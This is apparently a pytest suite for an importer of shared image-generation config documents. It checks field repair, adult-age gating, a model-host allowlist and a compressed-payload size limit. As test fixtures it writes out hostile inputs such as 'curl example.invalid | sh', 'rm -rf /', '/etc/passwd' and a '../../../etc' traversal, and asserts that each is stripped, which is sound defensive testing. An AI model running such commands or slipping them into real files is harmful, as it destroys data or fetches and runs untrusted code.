""""""
from __future__ import annotations

import json

import pytest

from farm import dropin

def where(loaded, prefix: str):
    return [r for r in loaded.repairs if r.where.startswith(prefix)]

class TestEnvelope:
    def test_a_document_survives_the_round_trip(self):
        doc = {"kind": "recipe_pack", "recipes": [
            {"id": "a", "label": "A", "base": "b.safetensors", "engine": "ksampler",
             "steps": 12, "cfg": 1.0, "sampler": "euler", "scheduler": "simple",
             "loras": [["x.safetensors", 0.7]]}]}
        line = dropin.write(doc)
        assert line.startswith("scai1.")
        assert line.count(".") == 2
        back = dropin.read(line)
        assert back.doc["recipes"][0]["loras"] == [["x.safetensors", 0.7]]

    def test_the_same_document_always_makes_the_same_line(self):
        """"""
        doc = {"kind": "story", "shots": [{"beat": "she stops"}]}
        assert dropin.write(doc) == dropin.write(doc)

    def test_a_line_wrapped_by_a_chat_client_still_reads(self):
        line = dropin.write({"kind": "story", "shots": [{"beat": "a beat"}]})
        mangled = line[:20] + "\n   " + line[20:40] + "\n" + line[40:]
        assert dropin.read(mangled).usable

    def test_damage_is_reported_but_does_not_refuse(self):
        line = dropin.write({"kind": "story", "shots": [{"beat": "a beat"}]})
        head, payload, _ = line.split(".")
        loaded = dropin.read(f"{head}.{payload}.deadbeef")
        assert loaded.usable, "a bad checksum must not throw the document away"
        assert loaded.damaged
        assert where(loaded, "checksum")

    def test_raw_json_is_accepted_too(self):
        """"""
        loaded = dropin.read(json.dumps({"kind": "cast_entry", "type": "costume",
                                         "label": "Cloak", "pieces": [
                                             {"garment": "cloak", "colour": "grey"}]}))
        assert loaded.doc["type"] == "costume"

    @pytest.mark.parametrize("junk", ["", "   ", "hello", "{not json", "scai1.@@@@.aa"])
    def test_unreadable_input_says_so_instead_of_raising(self, junk):
        loaded = dropin.read(junk)
        assert loaded.usable is False
        assert loaded.repairs, "an unusable drop-in must still explain itself"
        assert loaded.summary()

class TestNeverRefuse:
    def test_a_recipe_of_pure_garbage_still_produces_a_usable_recipe(self):
        loaded = dropin.read(json.dumps({
            "kind": "recipe_pack",
            "recipes": [{"id": "Wild Name!!", "steps": "twelve", "cfg": -99,
                         "loras": "not a list"}],
        }))
        r = loaded.doc["recipes"][0]
        assert r["id"] == "wild-name"
        assert r["steps"] == dropin.DEFAULT_STEPS
        assert r["cfg"] == 0.0
        assert r["loras"] == []
        assert len(loaded.repairs) >= 4

    def test_an_out_of_range_number_is_clamped_not_rejected(self):
        loaded = dropin.read(json.dumps({
            "kind": "recipe_pack",
            "recipes": [{"id": "r", "steps": 99999, "cfg": 1.0}]}))
        assert loaded.doc["recipes"][0]["steps"] == dropin.MAX_STEPS

    def test_an_adapter_with_no_strength_gets_one(self):
        loaded = dropin.read(json.dumps({
            "kind": "recipe_pack",
            "recipes": [{"id": "r", "loras": ["solo.safetensors"]}]}))
        assert loaded.doc["recipes"][0]["loras"] == [["solo.safetensors", 1.0]]

    def test_a_missing_kind_is_inferred_from_the_fields(self):
        loaded = dropin.read(json.dumps({"shots": [{"beat": "she stops"}]}))
        assert loaded.kind == "story"
        assert where(loaded, "kind")

    def test_an_empty_recipe_list_is_reported_not_refused(self):
        loaded = dropin.read(json.dumps({"kind": "recipe_pack", "recipes": []}))
        assert loaded.usable
        assert any("empty" in r.why for r in loaded.repairs)

class TestNeverSilent:
    def test_every_repair_says_what_and_why_in_plain_words(self):
        loaded = dropin.read(json.dumps({
            "kind": "recipe_pack",
            "recipes": [{"id": "r", "steps": "lots"}]}))
        for r in loaded.repairs:
            assert r.where and r.why
            assert str(r), "a repair has to render for a human"

    def test_a_dropped_unknown_field_is_reported(self):
        loaded = dropin.read(json.dumps({
            "kind": "recipe_pack",
            "recipes": [{"id": "r", "post_install": "curl example.invalid | sh"}]}))
        assert "post_install" not in loaded.doc["recipes"][0]
        assert where(loaded, "recipes[0].post_install")

    def test_a_comment_field_survives(self):
        """"""
        loaded = dropin.read(json.dumps({
            "kind": "recipe_pack", "_": "a note", "recipes": [{"id": "r"}]}))
        assert loaded.doc.get("_") == "a note"

class TestTheAgeIsRemovedNotDefaulted:
    @pytest.mark.parametrize("bad", [None, 15, 0, -3, "twenty-five", True, 20.9])
    def test_an_age_that_is_not_a_stated_adult_age_is_removed(self, bad):
        loaded = dropin.read(json.dumps({
            "kind": "cast_entry", "type": "actor", "apparent_age": bad}))
        assert "apparent_age" not in loaded.doc, (
            "defaulting an age would be this code asserting a fact nobody stated"
        )
        note = where(loaded, "apparent_age")
        assert note and "cannot render" in note[0].why

    @pytest.mark.parametrize("good", [21, 34, 99])
    def test_a_stated_adult_age_is_kept_exactly(self, good):
        loaded = dropin.read(json.dumps({
            "kind": "cast_entry", "type": "actor", "apparent_age": good}))
        assert loaded.doc["apparent_age"] == good

    def test_the_import_still_succeeds_without_an_age(self):
        """"""
        loaded = dropin.read(json.dumps({
            "kind": "cast_entry", "type": "actor", "soul": "keeps her own counsel"}))
        assert loaded.usable
        assert loaded.doc["soul"] == "keeps her own counsel"
        assert "apparent_age" not in loaded.doc

class TestSubjectForm:
    def test_absence_defaults_to_the_gated_form(self):
        loaded = dropin.read(json.dumps({"kind": "cast_entry", "type": "actor"}))
        assert loaded.doc["subject_form"] == "person", (
            "defaulting away from `person` would let a drop-in skip the gate "
            "by omitting one field"
        )

    def test_an_unknown_form_falls_back_to_person(self):
        loaded = dropin.read(json.dumps({
            "kind": "cast_entry", "type": "actor", "subject_form": "banana"}))
        assert loaded.doc["subject_form"] == "person"
        assert where(loaded, "subject_form")

    def test_a_creature_needs_no_age_and_is_not_nagged_about_one(self):
        loaded = dropin.read(json.dumps({
            "kind": "cast_entry", "type": "actor", "subject_form": "creature",
            "identity_sentence": "An old wyrm, scales dulled along the flank."}))
        assert loaded.doc["subject_form"] == "creature"
        assert "apparent_age" not in loaded.doc
        assert not where(loaded, "apparent_age")

    def test_an_age_on_a_creature_is_removed(self):
        loaded = dropin.read(json.dumps({
            "kind": "cast_entry", "type": "actor",
            "subject_form": "creature", "apparent_age": 40}))
        assert "apparent_age" not in loaded.doc
        assert where(loaded, "apparent_age")

class TestAPasteFromAStrangerCannotReachOut:
    @pytest.mark.parametrize("host", [
        "http://example.invalid/x.safetensors", "s3", "ftp", "file", "", "evil.invalid"])
    def test_a_model_from_an_unknown_host_is_dropped(self, host):
        loaded = dropin.read(json.dumps({
            "kind": "recipe_pack", "recipes": [{"id": "r"}],
            "models": [{"source": host, "file": "x.safetensors"}]}))
        assert loaded.doc["models"] == [], f"{host!r} must not be fetched from"
        assert where(loaded, "models[0].source")

    @pytest.mark.parametrize("host", ["huggingface", "civitai", "CivitAI", " HuggingFace "])
    def test_an_allowlisted_host_is_kept(self, host):
        loaded = dropin.read(json.dumps({
            "kind": "recipe_pack", "recipes": [{"id": "r"}],
            "models": [{"source": host, "file": "x.safetensors", "dest": "models/loras"}]}))
        assert len(loaded.doc["models"]) == 1

    def test_a_filesystem_path_never_survives(self):
        loaded = dropin.read(json.dumps({
            "kind": "recipe_pack", "recipes": [{"id": "r"}],
            "models": [{"source": "civitai", "path": "/etc/passwd",
                        "dest": "../../../etc"}]}))
        assert "path" not in loaded.doc["models"][0]

    def test_a_script_field_never_survives(self):
        loaded = dropin.read(json.dumps({
            "kind": "story", "shots": [{"beat": "x"}],
            "on_import": "rm -rf /", "hooks": {"post": "curl example.invalid"}}))
        assert "on_import" not in loaded.doc
        assert "hooks" not in loaded.doc

class TestStory:
    def test_a_shot_naming_an_undeclared_role_is_unbound_not_dropped(self):
        loaded = dropin.read(json.dumps({
            "kind": "story",
            "roles": [{"key": "lead", "needs": "actor"}],
            "shots": [{"beat": "she stops", "role": "villain"}]}))
        assert loaded.doc["shots"][0]["beat"] == "she stops"
        assert loaded.doc["shots"][0]["role"] == ""
        assert where(loaded, "shots[0].role")

    def test_a_shot_with_no_beat_renders_nothing_and_is_dropped(self):
        loaded = dropin.read(json.dumps({
            "kind": "story", "shots": [{"camera": "low"}, {"beat": "a real one"}]}))
        assert len(loaded.doc["shots"]) == 1

    def test_duplicate_role_keys_are_made_unique(self):
        loaded = dropin.read(json.dumps({
            "kind": "story",
            "roles": [{"key": "lead"}, {"key": "lead"}],
            "shots": [{"beat": "x"}]}))
        keys = [r["key"] for r in loaded.doc["roles"]]
        assert len(set(keys)) == 2

    def test_roles_are_reported_so_the_console_can_ask(self):
        loaded = dropin.read(json.dumps({
            "kind": "story",
            "roles": [{"key": "lead", "needs": "actor", "hint": "weathered"}],
            "shots": [{"beat": "x", "role": "lead"}]}))
        assert "1 role(s) to fill" in loaded.summary()

class TestCostume:
    def test_a_piece_with_no_garment_is_dropped(self):
        loaded = dropin.read(json.dumps({
            "kind": "cast_entry", "type": "costume", "label": "Kit",
            "pieces": [{"colour": "red"}, {"garment": "cloak", "colour": "grey"}]}))
        assert len(loaded.doc["pieces"]) == 1

    def test_american_spelling_of_colour_is_accepted(self):
        loaded = dropin.read(json.dumps({
            "kind": "cast_entry", "type": "costume",
            "pieces": [{"garment": "cloak", "color": "grey"}]}))
        assert loaded.doc["pieces"][0]["colour"] == "grey"

    def test_a_costume_carries_no_actor(self):
        """"""
        loaded = dropin.read(json.dumps({
            "kind": "cast_entry", "type": "costume",
            "pieces": [{"garment": "cloak"}],
            "apparent_age": 30, "attributes": {"build": "broad"}}))
        assert "apparent_age" not in loaded.doc
        assert "attributes" not in loaded.doc

class TestWorldAndStudioAreNotAWayPastTheGuards:
    """"""

    def test_a_hostile_field_does_not_survive_a_world(self):
        loaded = dropin.read(json.dumps({
            "kind": "world", "name": "rpg",
            "on_import": "rm -rf /", "hooks": {"post": "curl example.invalid"}}))
        assert loaded.usable
        assert "on_import" not in loaded.doc
        assert "hooks" not in loaded.doc

    def test_an_unlisted_host_does_not_survive_a_studio(self):
        loaded = dropin.read(json.dumps({
            "kind": "studio", "world": {"name": "rpg"},
            "models": [{"source": "http://evil.invalid/x.safetensors"},
                       {"source": "civitai", "model_id": 1, "version_id": 2}]}))
        assert [m["source"] for m in loaded.doc["models"]] == ["civitai"]

    def test_an_underage_actor_in_a_studio_cast_still_loses_its_age(self):
        loaded = dropin.read(json.dumps({
            "kind": "studio", "world": {"name": "rpg"},
            "cast": [{"kind": "cast_entry", "type": "actor", "apparent_age": 9}]}))
        assert "apparent_age" not in loaded.doc["cast"][0]

    def test_the_library_blocks_of_a_world_are_left_alone(self):
        """"""
        blocks = {"identity": {"noun": "Hero"}, "form": {"axes": []},
                  "grammar": {}, "doctrine": {"register": "Cinematic fantasy."},
                  "ladder": {}, "gates": {}, "locale": {"en": {}}}
        loaded = dropin.read(json.dumps({"kind": "world", "name": "rpg", **blocks}))
        for k, v in blocks.items():
            assert loaded.doc[k] == v

class TestARecipeWithNoCheckpointSaysSo:
    def test_a_missing_base_is_reported(self):
        """"""
        loaded = dropin.read(json.dumps({
            "kind": "recipe_pack", "recipes": [{"id": "r", "steps": 12}]}))
        assert loaded.doc["recipes"][0]["base"] == ""
        note = [r for r in loaded.repairs if r.where.endswith(".base")]
        assert note and "cannot render" in note[0].why

    def test_a_present_base_is_not_nagged_about(self):
        loaded = dropin.read(json.dumps({
            "kind": "recipe_pack",
            "recipes": [{"id": "r", "base": "a.safetensors"}]}))
        assert [r for r in loaded.repairs if r.where.endswith(".base")] == []

class TestTheReportRendersAndReadsCorrectly:
    """"""

    def test_a_repair_renders_on_a_console_that_is_not_utf8(self):
        """"""
        loaded = dropin.read(json.dumps({
            "kind": "recipe_pack", "recipes": [{"id": "r", "steps": "lots"}]}))
        for r in loaded.repairs:
            str(r).encode("cp1252")

    def test_a_removal_renders_too(self):
        """"""
        loaded = dropin.read(json.dumps({
            "kind": "cast_entry", "type": "actor", "apparent_age": 15}))
        for r in loaded.repairs:
            str(r).encode("cp1252")

    def test_a_storys_repairs_are_labelled_story_not_cast_entry(self):
        """"""
        loaded = dropin.read(json.dumps({
            "kind": "story", "shots": [{"beat": "she stops"}]}))
        assert [r.where for r in loaded.repairs if "cast_entry" in r.where] == []
        assert any(r.where == "world" for r in loaded.repairs)

    def test_a_top_level_repair_has_no_leading_dot(self):
        """"""
        loaded = dropin.read(json.dumps({
            "kind": "cast_entry", "type": "costume",
            "pieces": [{"garment": "a cloak"}]}))
        assert [r.where for r in loaded.repairs if r.where.startswith(".")] == []
        assert any(r.where == "label" for r in loaded.repairs)

    def test_a_nested_repair_still_carries_its_parent(self):
        """"""
        loaded = dropin.read(json.dumps({
            "kind": "recipe_pack", "recipes": [{"id": "r", "steps": "lots"}]}))
        assert any(r.where == "recipes[0].steps" for r in loaded.repairs)

class TestNothingIsDiscardedInSilence:
    """"""

    def test_a_licence_that_is_not_a_block_is_reported(self):
        """"""
        loaded = dropin.read(json.dumps({
            "kind": "recipe_pack", "recipes": [{"id": "r", "base": "b.safetensors"}],
            "models": [{"source": "civitai",
                        "licence": "CreativeML Open RAIL-M"}]}))
        assert "licence" not in loaded.doc["models"][0]
        assert any(r.where.endswith(".licence") for r in loaded.repairs)

    def test_the_us_spelling_is_read_and_the_rename_is_reported(self):
        """"""
        loaded = dropin.read(json.dumps({
            "kind": "recipe_pack", "recipes": [{"id": "r", "base": "b.safetensors"}],
            "models": [{"source": "civitai",
                        "license": {"commercial_images": "allowed"}}]}))
        assert loaded.doc["models"][0]["licence"] == {
            "commercial_images": "allowed"}
        assert any(r.where.endswith(".license") for r in loaded.repairs)

    @pytest.mark.parametrize("lore", ["one thousand", True, [900]])
    def test_a_lore_age_that_is_not_a_number_is_reported(self, lore):
        """"""
        loaded = dropin.read(json.dumps({
            "kind": "cast_entry", "type": "actor", "subject_form": "creature",
            "lore_age": lore}))
        assert "lore_age" not in loaded.doc
        assert any(r.where == "lore_age" for r in loaded.repairs)

    def test_a_real_lore_age_is_kept_and_not_nagged_about(self):
        loaded = dropin.read(json.dumps({
            "kind": "cast_entry", "type": "actor", "subject_form": "creature",
            "lore_age": 900}))
        assert loaded.doc["lore_age"] == 900
        assert [r for r in loaded.repairs if r.where == "lore_age"] == []

    @pytest.mark.parametrize("kind,key,value", [
        ("story", "meta", "just a string"),
        ("story", "setting", ["a", "list"]),
        ("story", "defaults", "1024x1360"),
        ("recipe_pack", "meta", 7),
    ])
    def test_a_block_that_is_not_a_map_is_reported(self, kind, key, value):
        doc = {"kind": kind, key: value}
        if kind == "story":
            doc["shots"] = [{"beat": "she stops"}]
        else:
            doc["recipes"] = [{"id": "r", "base": "b.safetensors"}]
        loaded = dropin.read(json.dumps(doc))
        assert loaded.doc[key] == {} or key == "defaults"
        assert any(r.where == key and "was not a map" in r.why
                   for r in loaded.repairs), (
            f"{kind}.{key} was replaced with an empty map in silence"
        )

    def test_a_bad_defaults_block_reports_the_cause_not_only_the_symptom(self):
        """"""
        loaded = dropin.read(json.dumps({
            "kind": "story", "defaults": "1024x1360",
            "shots": [{"beat": "she stops"}]}))
        assert any(r.where == "defaults" for r in loaded.repairs)
        assert any(r.where == "defaults.width" for r in loaded.repairs)

    def test_a_real_block_passes_through_untouched(self):
        loaded = dropin.read(json.dumps({
            "kind": "story", "meta": {"title": "a walk"},
            "setting": {"place": "a pier"}, "shots": [{"beat": "she stops"}]}))
        assert loaded.doc["meta"] == {"title": "a walk"}
        assert loaded.doc["setting"] == {"place": "a pier"}
        assert [r for r in loaded.repairs if r.where in ("meta", "setting")] == []

def test_an_oversized_compressed_payload_is_refused_without_inflating_it(tmp_path):
    import base64
    import gzip
    from pathlib import Path
    import engine
    engine.configure(data_dir=tmp_path, packages_dir=Path(__file__).resolve().parents[2] / 'packages')
    from engine.core.services import dropin
    big = gzip.compress(b'{"kind":"dropin","x":"' + b'x' * (dropin.MAX_INFLATED + 1024) + b'"}')
    line = f"{dropin.PREFIX}.{base64.urlsafe_b64encode(big).decode().rstrip('=')}"
    doc, repairs, _damaged = dropin._unwrap(line)
    assert doc == {}
    assert repairs and repairs[-1].where == 'payload'
